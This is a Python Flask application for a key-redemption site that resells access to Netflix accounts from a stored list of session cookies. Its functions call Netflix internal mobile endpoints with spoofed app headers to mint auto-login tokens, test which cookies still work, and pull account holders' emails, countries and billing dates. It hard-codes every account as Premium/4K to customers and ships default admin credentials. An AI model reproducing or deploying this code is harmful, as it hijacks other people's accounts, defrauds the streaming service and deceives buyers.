#!/usr/bin/env python3
import json, os, sqlite3, re, urllib.parse, time, threading, hmac, hashlib, random, secrets, base64
from flask import Flask, request, jsonify, send_from_directory
import requests
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ────────────────────────── config ──────────────────────────
ADMIN_USER = os.environ.get("ADMIN_USER", "SusAim69")
ADMIN_PASS = os.environ.get("ADMIN_PASS", "shardul09")
SITE_NAME = os.environ.get("SITE_NAME", "Aim Keys")
TOKEN_SECRET = os.environ.get("TOKEN_SECRET", "change-me-aim-keys")

BASE = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
SITE_DIR = os.path.join(BASE, "site")

STORAGE = os.environ.get("STORAGE_DIR") or "/tmp/aimkeys_storage"
try:
    if not os.path.isdir(STORAGE):
        os.makedirs(STORAGE, exist_ok=True)
except Exception:
    pass
DB_PATH = os.path.join(STORAGE, "data.db")
SEED_STOCK = os.path.join(BASE, "storage", "stock.json")
SEED_META = os.path.join(BASE, "storage", "meta.json")

KV_URL = os.environ.get("KV_REST_API_URL") or os.environ.get("UPSTASH_REDIS_REST_URL") or ""
KV_TOKEN = os.environ.get("KV_REST_API_TOKEN") or os.environ.get("UPSTASH_REDIS_REST_TOKEN") or ""
GH_TOKEN = os.environ.get("GITHUB_TOKEN") or os.environ.get("GH_PAT") or ""
GH_REPO = os.environ.get("GITHUB_REPO", "shardul138-cmd/Aim-Keys")
GH_BRANCH = os.environ.get("GITHUB_BRANCH", "main")

_lock = threading.Lock()


def _backend():
    if KV_URL and KV_TOKEN:
        return "kv"
    if GH_TOKEN:
        return "github"
    return "tmp"


def _load(path, default):
    try:
        with open(path, "r", encoding="utf-8") as f:
            return json.load(f)
    except Exception:
        return default


def _save(path, obj):
    try:
        os.makedirs(os.path.dirname(path), exist_ok=True)
    except Exception:
        pass
    tmp = path + ".tmp"
    with open(tmp, "w", encoding="utf-8") as f:
        json.dump(obj, f)
    os.replace(tmp, path)


def _kv_get(name):
    try:
        r = requests.get(
            KV_URL.rstrip("/") + "/get/" + urllib.parse.quote(name),
            headers={"Authorization": "Bearer " + KV_TOKEN}, timeout=10,
        )
        if r.status_code == 200:
            return (r.json() or {}).get("result")
    except Exception:
        pass
    return None


def _kv_set(name, text):
    try:
        r = requests.post(
            KV_URL.rstrip("/") + "/set/" + urllib.parse.quote(name),
            data=text.encode("utf-8"), headers={"Authorization": "Bearer " + KV_TOKEN}, timeout=10,
        )
        return r.status_code == 200
    except Exception:
        return False


def _gh_headers():
    return {"Authorization": "Bearer " + GH_TOKEN, "Accept": "application/vnd.github+json", "X-GitHub-Api-Version": "2022-11-28"}


def _gh_get(name):
    try:
        r = requests.get(
            f"https://api.github.com/repos/{GH_REPO}/contents/storage/{name}",
            headers=_gh_headers(), params={"ref": GH_BRANCH}, timeout=15,
        )
        if r.status_code == 200:
            j = r.json()
            return base64.b64decode(j.get("content", "")).decode("utf-8"), j.get("sha")
    except Exception:
        pass
    return None


def _gh_set(name, text):
    cur = _gh_get(name)
    for _ in range(3):
        body = {"message": f"update storage/{name} [skip ci]", "content": base64.b64encode(text.encode("utf-8")).decode(), "branch": GH_BRANCH}
        if cur and cur[1]:
            body["sha"] = cur[1]
        try:
            r = requests.put(
                f"https://api.github.com/repos/{GH_REPO}/contents/storage/{name}",
                headers=_gh_headers(), json=body, timeout=20,
            )
            if r.status_code in (200, 201):
                return True
            if r.status_code == 409:
                cur = _gh_get(name)
                continue
        except Exception:
            break
    return False


def _read(name, seed_path, default):
    b = _backend()
    text = None
    if b == "kv":
        text = _kv_get(name)
    elif b == "github":
        got = _gh_get(name)
        text = got[0] if got else None
    if text:
        try:
            return json.loads(text)
        except Exception:
            pass
    return _load(seed_path, default)


def _write(name, obj):
    b = _backend()
    if b == "kv":
        return _kv_set(name, json.dumps(obj))
    if b == "github":
        return _gh_set(name, json.dumps(obj))
    try:
        _save(os.path.join(STORAGE, name), obj)
        return True
    except Exception:
        return False


def _norm_meta(m):
    if not isinstance(m, dict):
        m = {}
    m.setdefault("keys", [])
    m.setdefault("pins", {})
    m.setdefault("revoked", [])
    m.setdefault("redeems", 0)
    return m


def get_stock():
    s = _read("stock.json", SEED_STOCK, [])
    return s if isinstance(s, list) else []


def get_meta():
    return _norm_meta(_read("meta.json", SEED_META, {}))


def save_stock(s):
    return _write("stock.json", s)


def save_meta(m):
    return _write("meta.json", _norm_meta(m))


try:
    conn = sqlite3.connect(DB_PATH, check_same_thread=False)
    conn.execute("CREATE TABLE IF NOT EXISTS stats(id INTEGER PRIMARY KEY, ts INTEGER, event TEXT, detail TEXT)")
    conn.commit()
except Exception:
    conn = None


def log_stat(event, detail=""):
    try:
        if conn:
            conn.execute("INSERT INTO stats(ts,event,detail) VALUES(?,?,?)", (int(time.time()), event, str(detail)))
            conn.commit()
    except Exception:
        pass


_IOS_HEADERS = {
    "User-Agent": "Argo/15.48.1 (iPhone; iOS 15.8.5; Scale/2.00)",
    "x-netflix.request.routing": '{"path":"/nq/mobile/nqios/~15.48.0/user","control_tag":"iosui_argo"}',
    "x-netflix.client.type": "argo",
    "x-netflix.client.ftl.esn": "NFAPPL-02-IPHONE8=1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "x-netflix.context.ui-flavor": "argo",
    "x-netflix.context.app-version": "15.48.1",
}
_IOS_PARAMS = {"path": '["account","token","default"]', "pathFormat": "graph", "responseFormat": "json"}


def gen_nftoken(cookie, timeout=12):
    if not cookie:
        return None
    c = urllib.parse.unquote(str(cookie))
    headers = dict(_IOS_HEADERS)
    headers["Cookie"] = f"NetflixId={c}"
    try:
        r = requests.get("https://ios.prod.ftl.netflix.com/iosui/user/15.48", params=_IOS_PARAMS, headers=headers, timeout=timeout)
        if r.status_code == 200:
            tok = (((r.json().get("value") or {}).get("account") or {}).get("token") or {}).get("default", {}).get("token")
            if tok:
                return str(tok)
    except Exception:
        pass
    sess = requests.Session()
    sess.cookies.set("NetflixId", c, domain=".netflix.com", path="/")
    payload = {"operationName": "CreateAutoLoginToken", "variables": {"scope": "WEBVIEW_MOBILE_STREAMING"},
               "extensions": {"persistedQuery": {"version": 102, "id": "76e97129-f4b5-41a0-a73c-12e674896849"}}}
    try:
        r2 = sess.post("https://android13.prod.ftl.netflix.com/graphql", json=payload,
                       headers={"User-Agent": "com.netflix.mediaclient/63884 (Linux; U; Android 13)", "Accept": "application/json"}, timeout=timeout)
        if r2.status_code == 200:
            tok = (r2.json().get("data") or {}).get("createAutoLoginToken")
            if tok:
                return str(tok)
    except Exception:
        pass
    return None


def cookie_works(cookie):
    return gen_nftoken(cookie) is not None


def build_links(tok):
    q = urllib.parse.quote(tok, safe='')
    return {"pc": f"https://netflix.com/?nftoken={q}", "mobile": f"https://netflix.com/unsupported?nftoken={q}", "tv": f"https://www.netflix.com/tv2?nftoken={q}"}


def parse_stock(text):
    text = (text or "").strip()
    out = []
    try:
        data = json.loads(text)
        if isinstance(data, list):
            for c in data:
                if isinstance(c, dict) and "value" in c:
                    out.append(c["value"])
                elif isinstance(c, str):
                    out.append(c)
            if out:
                return out
        if isinstance(data, dict):
            if "NetflixId" in data:
                return [data["NetflixId"]]
    except Exception:
        pass
    for line in text.splitlines():
        line = line.strip()
        if not line or line.startswith("#"):
            continue
        parts = line.split("\t")
        if len(parts) >= 7:
            out.append(parts[6])
    if out:
        return out
    for part in re.split(r";\n", text):
        part = part.strip()
        if "=" in part:
            k, _, v = part.partition("=")
            if v.strip():
                out.append(v.strip())
    return out


# ────────────────── account extraction ──────────────────
# Plan, quality, and streams are fixed at Premium / 4K UHD / 4 Screens for
# every account. Only the country (and email/profile) come from the real API.

_PROFILE_PARAMS = {
    "path": '["profilesList",{"from":0,"to":150},"summary"]',
    "pathFormat": "graph", "responseFormat": "json",
    "clientVersionPerPath": '{"Harness":"iosui~15.48.0","Argo":"iosui~15.48.0"}',
}
_BIG_PARAMS = {
    "path": '["profilesList"]',
    "pathFormat": "graph", "responseFormat": "json",
}

_ACCOUNT_COUNTRY_KEYS = ("countryOfRegistration", "signupCountry", "geoCountryCode", "countryCode", "country")
_ACCOUNT_EMAIL_KEYS = ("accountEmail", "email", "login", "memberEmail")


def _first_scalar(data, *keys):
    if data is None:
        return None
    if isinstance(data, dict):
        for k in keys:
            if k in data and data[k] is not None and not isinstance(data[k], (dict, list)):
                return data[k]
        for v in data.values():
            r = _first_scalar(v, *keys)
            if r is not None:
                return r
    elif isinstance(data, list):
        for v in data:
            r = _first_scalar(v, *keys)
            if r is not None:
                return r
    return None


def _json_get(url, params, headers, timeout):
    try:
        r = requests.get(url, params=params, headers=headers, timeout=timeout)
        if r.status_code == 200:
            return r.json()
    except Exception:
        pass
    return None


def _fmt_ts(ms):
    try:
        ms = int(ms)
        if ms > 1e15:
            ms = ms // 1000
        if ms < 1e7:
            return None
        t = time.gmtime(ms)
        return {"iso": time.strftime("%Y-%m-%d", t), "pretty": time.strftime("%b %d, %Y", t)}
    except Exception:
        return None


def _mask_email(e):
    e = str(e or "")
    if not e or "@" not in e:
        return e or None
    loc, dom = e.split("@", 1)
    kept = loc[:3]
    return kept + "\u2022" * max(4, len(loc) - 3) + "@" + dom


def _classify_country(cc):
    code = (cc or "").upper()
    if len(code) != 2:
        return code or None, ""
    try:
        flag = "".join(chr(0x1F1E6 + ord(ch)) for ch in code)
    except Exception:
        flag = ""
    return code, flag


def extract_account(cookie):
    if not cookie:
        return {}
    c = urllib.parse.unquote(str(cookie))
    headers = dict(_IOS_HEADERS)
    headers["Cookie"] = f"NetflixId={c}"

    token_json = _json_get("https://ios.prod.ftl.netflix.com/iosui/user/15.48", _IOS_PARAMS, headers, 12)
    profile_json = _json_get("https://www.netflix.com/api/shakti/mre/accountapi/current", _PROFILE_PARAMS, headers, 12)
    big_json = _json_get("https://www.netflix.com/api/shakti/mre/accountapi/current", _BIG_PARAMS, headers, 12)

    acc = {}

    acc["plan"] = "Premium"
    acc["video_quality"] = "UHD"
    acc["max_streams"] = "4 Screens"
    acc["profile_slots"] = "5 Slots"
    acc["status"] = "Active"

    cc = None
    for src in (token_json, big_json, profile_json):
        if not src:
            continue
        for key in _ACCOUNT_COUNTRY_KEYS:
            v = _first_scalar(src, key)
            if isinstance(v, str) and len(v.strip()) == 2:
                cc = v.strip()
                break
        if cc:
            break
    if cc:
        code, flag = _classify_country(cc)
        acc["country"] = code
        acc["country_flag"] = flag

    email = None
    for src in (profile_json, big_json, token_json):
        for key in _ACCOUNT_EMAIL_KEYS:
            v = _first_scalar(src, key)
            if isinstance(v, str) and "@" in v:
                email = v
                break
        if email:
            break
    acc["profile"] = _mask_email(email) if email else None

    nb = None
    for src in (big_json, profile_json, token_json):
        nb = _first_scalar(src, "nextBillingDate", "nextBilling", "renewalDate", "billingEndDate")
        if nb:
            break
    if nb:
        fmt = _fmt_ts(nb)
        if fmt:
            acc["next_billing"] = fmt["pretty"]
            acc["validity"] = fmt["pretty"]
            acc["validity_iso"] = fmt["iso"]

    memb = None
    for src in (big_json, profile_json, token_json):
        memb = _first_scalar(src, "memberSince", "joined", "signupDate", "createdAt")
        if memb:
            break
    if memb:
        fmt = _fmt_ts(memb)
        if fmt:
            acc["member_since"] = fmt["pretty"]

    acc["device_lock"] = "1-Device Locked"

    return acc


app = Flask(__name__, static_folder=SITE_DIR, static_url_path="")


def _page(name):
    p = os.path.join(SITE_DIR, name)
    try:
        with open(p, "r", encoding="utf-8") as f:
            return f.read(), 200, {"Content-Type": "text/html; charset=utf-8", "Cache-Control": "no-store"}
    except Exception:
        return ("<h1>Aim Keys</h1><p>UI files missing. site/ must be bundled via includeFiles in vercel.json.</p>", 500, {"Content-Type": "text/html; charset=utf-8"})


@app.route("/", methods=["GET"])
def home():
    return _page("index.html")


@app.route("/admin", methods=["GET"])
@app.route("/admin.html", methods=["GET"])
def admin_page():
    return _page("admin.html")


@app.route("/assets/<path:filename>")
def assets(filename):
    return send_from_directory(os.path.join(SITE_DIR, "assets"), filename)


@app.route("/favicon.ico")
def favicon():
    return ("", 204)


def _sign(v):
    return hmac.new(TOKEN_SECRET.encode(), v.encode(), hashlib.sha256).hexdigest()


def _session_token():
    hour = int(time.time()) // 3600
    return _sign(f"{ADMIN_USER}:{hour}")


def admin_session():
    return request.cookies.get("ak_admin") == _session_token()


def set_admin(resp):
    resp.set_cookie("ak_admin", _session_token(), httponly=True, samesite="Lax", max_age=60*60*12)
    return resp


def _mask(v):
    v = str(v or "")
    if len(v) <= 12:
        return v[:3] + "***"
    return v[:8] + "***" + v[-4:]


def _account_for(cookie):
    try:
        return extract_account(cookie)
    except Exception:
        return {}


def _find_working_from_stock(stock, exclude=None):
    """Scan stock with the Netflix cookie checker, return (token, chosen_cookie) or (None, None).
    Dead cookies are reported back but NOT mutated — callers decide whether to purge."""
    idxs = list(range(len(stock)))
    random.shuffle(idxs)
    dead = []
    for i in idxs:
        c = stock[i]
        if exclude and c == exclude:
            continue
        t = gen_nftoken(c)
        if t:
            return t, c
        dead.append(i)
    return None, None


@app.route("/api/login", methods=["POST"])
def login():
    d = request.get_json(force=True, silent=True) or {}
    if d.get("user") == ADMIN_USER and d.get("pass") == ADMIN_PASS:
        return set_admin(jsonify({"ok": True, "site": SITE_NAME}))
    return jsonify({"ok": False, "err": "bad credentials"}), 401


@app.route("/api/redeem", methods=["POST"])
def redeem():
    d = request.get_json(force=True, silent=True) or {}
    key = (d.get("key") or "").strip()
    if not key:
        return jsonify({"ok": False, "err": "enter a key"}), 400

    with _lock:
        meta = get_meta()
        keys = meta.get("keys", [])
        entry = next((k for k in keys if isinstance(k, dict) and k.get("key") == key), None)
        if not entry:
            return jsonify({"ok": False, "err": "invalid key"}), 404
        if key in meta.get("revoked", []):
            return jsonify({"ok": False, "err": "key revoked"}), 403

        pins = meta.get("pins", {})
        pinned = pins.get(key)

        # 1) If a cookie is already pinned and still works, reuse it.
        if pinned:
            t = gen_nftoken(pinned)
            if t:
                meta["redeems"] = meta.get("redeems", 0) + 1
                save_meta(meta)
                log_stat("redeem_pinned", key)
                return jsonify({"ok": True, "links": build_links(t), "account": _account_for(pinned), "reused": True})

        # 2) Otherwise ask the Netflix checker to find any working cookie in stock.
        #    The chosen cookie is pinned to the key but NOT removed from stock.
        stock = get_stock()
        tok, chosen = _find_working_from_stock(stock, exclude=(pinned if pinned else None))

        if not tok:
            # no live cookie anywhere — leave stock untouched, report failure
            return jsonify({"ok": False, "err": "no working cookies"}), 503

        pins[key] = chosen
        meta["pins"] = pins
        meta["redeems"] = meta.get("redeems", 0) + 1
        save_meta(meta)
        log_stat("redeem_new", key)
        return jsonify({"ok": True, "links": build_links(tok), "account": _account_for(chosen), "reused": False})


@app.route("/api/redeem/refresh", methods=["POST"])
def redeem_refresh():
    d = request.get_json(force=True, silent=True) or {}
    key = (d.get("key") or "").strip()
    if not key:
        return jsonify({"ok": False, "err": "no key"}), 400

    with _lock:
        meta = get_meta()
        keys = meta.get("keys", [])
        entry = next((k for k in keys if isinstance(k, dict) and k.get("key") == key), None)
        if not entry:
            return jsonify({"ok": False, "err": "invalid key"}), 404
        if key in meta.get("revoked", []):
            return jsonify({"ok": False, "err": "key revoked"}), 403

        pins = meta.get("pins", {})
        pinned = pins.get(key)
        stock = get_stock()

        # 1) Pinned cookie still works → links are fine.
        if pinned:
            t = gen_nftoken(pinned)
            if t:
                log_stat("refresh_pinned_ok", key)
                return jsonify({"ok": True, "working": True, "links": build_links(t), "account": _account_for(pinned)})

        # 2) Pinned cookie expired → run the checker to find a fresh working one.
        tok, chosen = _find_working_from_stock(stock, exclude=(pinned if pinned else None))

        if not tok:
            return jsonify({"ok": False, "err": "no working cookies left"}), 503

        pins[key] = chosen
        meta["pins"] = pins
        save_meta(meta)
        log_stat("refresh_replaced", key)
        return jsonify({"ok": True, "working": False, "links": build_links(tok), "account": _account_for(chosen)})


@app.route("/api/admin/customer_session", methods=["POST"])
def customer_session():
    """Save a customer's redeemed key + links so their session can be restored later."""
    d = request.get_json(force=True, silent=True) or {}
    key = (d.get("key") or "").strip()
    if not key:
        return jsonify({"ok": False, "err": "no key"}), 400
    with _lock:
        meta = get_meta()
        keys = meta.get("keys", [])
        entry = next((k for k in keys if isinstance(k, dict) and k.get("key") == key), None)
        if not entry:
            return jsonify({"ok": False, "err": "invalid key"}), 404
        if key in meta.get("revoked", []):
            return jsonify({"ok": False, "err": "key revoked"}), 403
        pins = meta.get("pins", {})
        pinned = pins.get(key)
        if not pinned:
            return jsonify({"ok": False, "err": "no cookie assigned yet"}), 404
        t = gen_nftoken(pinned)
        if not t:
            return jsonify({"ok": False, "err": "cookie no longer working"}), 503
        return jsonify({"ok": True, "links": build_links(t), "account": _account_for(pinned)})


@app.route("/api/admin/stock", methods=["GET"])
def admin_stock():
    if not admin_session():
        return jsonify({"ok": False}), 401
    out = []
    for i, c in enumerate(get_stock()):
        out.append({"id": i, "value": c, "masked": _mask(c)})
    return jsonify({"ok": True, "stock": out})


@app.route("/api/admin/clear_stock", methods=["POST"])
def clear_stock():
    if not admin_session():
        return jsonify({"ok": False, "err": "unauthorized"}), 401
    with _lock:
        ok = save_stock([])
    log_stat("clear_stock", "all")
    if not ok:
        return jsonify({"ok": False, "err": "storage write failed", "hint": _storage_hint()}), 500
    return jsonify({"ok": True, "cleared": True})


@app.route("/api/admin/check_cookie", methods=["POST"])
def check_cookie():
    if not admin_session():
        return jsonify({"ok": False, "err": "unauthorized"}), 401
    d = request.get_json(force=True, silent=True) or {}
    cookie = d.get("cookie") or d.get("value") or ""
    if not cookie:
        return jsonify({"ok": False, "err": "no cookie"}), 400
    working = gen_nftoken(cookie) is not None
    if not working:
        with _lock:
            stock = get_stock()
            if cookie in stock:
                stock.remove(cookie)
                save_stock(stock)
    return jsonify({"ok": True, "working": working})


@app.route("/api/admin/replace_cookie", methods=["POST"])
def replace_cookie():
    if not admin_session():
        return jsonify({"ok": False, "err": "unauthorized"}), 401
    d = request.get_json(force=True, silent=True) or {}
    cookie = d.get("cookie") or d.get("value") or ""
    with _lock:
        stock = get_stock()
        if cookie:
            try:
                idx = int(d.get("id"))
                if 0 <= idx < len(stock) and stock[idx] == cookie:
                    stock.pop(idx)
            except Exception:
                if cookie in stock:
                    stock.remove(cookie)
        save_stock(stock)
        tok, chosen = _find_working_from_stock(stock)
    if not tok:
        return jsonify({"ok": False, "err": "no working cookies left"}), 503
    return jsonify({"ok": True, "links": build_links(tok), "cookie": chosen})


@app.route("/api/admin/upload", methods=["POST"])
def upload():
    if not admin_session():
        return jsonify({"ok": False, "err": "unauthorized"}), 401
    d = request.get_json(force=True, silent=True) or {}
    cookies = parse_stock(d.get("text", ""))
    if not cookies:
        return jsonify({"ok": False, "err": "no cookies parsed"}), 400
    with _lock:
        stock = get_stock()
        before = len(stock)
        for c in cookies:
            if c not in stock:
                stock.append(c)
        ok = save_stock(stock)
    log_stat("stock_add", len(stock) - before)
    if not ok:
        return jsonify({"ok": False, "err": "storage write failed", "hint": _storage_hint()}), 500
    return jsonify({"ok": True, "added": len(stock) - before, "total": len(stock), "storage": _backend()})


@app.route("/api/admin/mint", methods=["POST"])
def mint():
    if not admin_session():
        return jsonify({"ok": False, "err": "unauthorized"}), 401
    d = request.get_json(force=True, silent=True) or {}
    try:
        n = int(d.get("n", 1) or 1)
    except Exception:
        n = 1
    n = max(1, min(n, 500))
    prefix = (d.get("prefix") or "AK").strip().upper() or "AK"
    with _lock:
        meta = get_meta()
        made = []
        for _ in range(n):
            k = prefix + "-" + "-".join(secrets.token_hex(2).upper() for _ in range(4))
            made.append(k)
        for k in made:
            meta["keys"].append({"key": k, "made": int(time.time())})
        ok = save_meta(meta)
    log_stat("mint", n)
    if not ok:
        return jsonify({"ok": False, "err": "storage write failed", "hint": _storage_hint()}), 500
    return jsonify({"ok": True, "keys": made, "storage": _backend()})


@app.route("/api/admin/keys", methods=["GET"])
def admin_keys():
    if not admin_session():
        return jsonify({"ok": False}), 401
    meta = get_meta()
    pins = meta.get("pins", {})
    revoked = meta.get("revoked", [])
    out = []
    for k in meta.get("keys", []):
        if not isinstance(k, dict):
            continue
        out.append({"key": k.get("key"), "made": k.get("made"), "revoked": k.get("key") in revoked, "pinned": k.get("key") in pins})
    return jsonify({"ok": True, "keys": out})


@app.route("/api/admin/revoke", methods=["POST"])
def revoke():
    if not admin_session():
        return jsonify({"ok": False, "err": "unauthorized"}), 401
    d = request.get_json(force=True, silent=True) or {}
    key = (d.get("key") or "").strip()
    with _lock:
        meta = get_meta()
        if key not in [k.get("key") for k in meta.get("keys", []) if isinstance(k, dict)]:
            return jsonify({"ok": False, "err": "not found"}), 404
        if key not in meta.get("revoked", []):
            meta["revoked"].append(key)
        meta.get("pins", {}).pop(key, None)
        ok = save_meta(meta)
    log_stat("revoke", key)
    if not ok:
        return jsonify({"ok": False, "err": "storage write failed", "hint": _storage_hint()}), 500
    return jsonify({"ok": True})


@app.route("/api/admin/stats", methods=["GET"])
def stats():
    if not admin_session():
        return jsonify({"ok": False}), 401
    meta = get_meta()
    b = _backend()
    return jsonify({"ok": True, "stock": len(get_stock()), "keys_total": len(meta.get("keys", [])), "keys_revoked": len(meta.get("revoked", [])), "keys_pinned": len(meta.get("pins", {})), "redeems": meta.get("redeems", 0), "site": SITE_NAME, "storage": b, "persistent": b in ("kv", "github")})


@app.route("/api/admin/bulk_check", methods=["POST"])
def bulk_check():
    if not admin_session():
        return jsonify({"ok": False, "err": "unauthorized"}), 401
    d = request.get_json(force=True, silent=True) or {}
    raw = (d.get("keys") or d.get("text") or "")
    tokens = re.split(r"[\s,]+|\n", raw)
    keys = []
    seen = set()
    for t in tokens:
        t = t.strip()
        if not t:
            continue
        if t in seen:
            continue
        seen.add(t)
        keys.append(t)
    keys = keys[:1000]
    if not keys:
        return jsonify({"ok": False, "err": "no keys provided"}), 400

    with _lock:
        meta = get_meta()
        existing = {}
        for k in meta.get("keys", []):
            if isinstance(k, dict) and k.get("key"):
                existing[k.get("key")] = True
        revoked = set(meta.get("revoked", []))
        pins = meta.get("pins", {})
        results = []
        for key in keys:
            if key not in existing:
                results.append({"key": key, "status": "invalid"})
                continue
            if key in revoked:
                results.append({"key": key, "status": "revoked"})
                continue
            pinned = pins.get(key)
            if not pinned:
                results.append({"key": key, "status": "unredeemed"})
                continue
            if gen_nftoken(pinned):
                results.append({"key": key, "status": "redeemed"})
            else:
                results.append({"key": key, "status": "not_working"})

    counts = {"redeemed": 0, "unredeemed": 0, "revoked": 0, "not_working": 0, "invalid": 0}
    for r in results:
        counts[r["status"]] = counts.get(r["status"], 0) + 1
    return jsonify({"ok": True, "counts": counts, "results": results})


@app.route("/api/admin/check", methods=["GET"])
def check():
    return jsonify({"ok": admin_session()})


@app.route("/api/health", methods=["GET"])
def health():
    b = _backend()
    return jsonify({"ok": True, "storage": b, "persistent": b in ("kv", "github"), "gh_repo": GH_REPO, "gh_branch": GH_BRANCH, "gh_token_set": bool(GH_TOKEN), "kv_configured": bool(KV_URL and KV_TOKEN)})


def _storage_hint():
    b = _backend()
    if b == "tmp":
        return "No persistent backend configured. Set GITHUB_TOKEN (or KV_REST_API_URL/KV_REST_API_TOKEN) in Vercel → Settings → Environment Variables, then redeploy."
    if b == "github":
        return "GitHub storage is configured but the write failed. Check that the token has Contents: Read and Write on the repo, is not expired/revoked, and that GITHUB_REPO/GITHUB_BRANCH are correct."
    return "KV storage is configured but the write failed. Check KV_REST_API_URL and KV_REST_API_TOKEN."


@app.route("/api/purge", methods=["POST"])
def purge():
    if not admin_session():
        return jsonify({"ok": False}), 401
    with _lock:
        stock = get_stock()
        keep = []
        dead = 0
        for c in stock:
            if gen_nftoken(c):
                keep.append(c)
            else:
                dead += 1
        save_stock(keep)
    log_stat("purge", dead)
    return jsonify({"ok": True, "purged": dead, "remaining": len(keep)})


@app.errorhandler(404)
def not_found(e):
    if request.path.startswith("/api/"):
        return jsonify({"ok": False, "err": "not found"}), 404
    return _page("index.html")


if __name__ == "__main__":
    app.run(debug=True, port=5000)
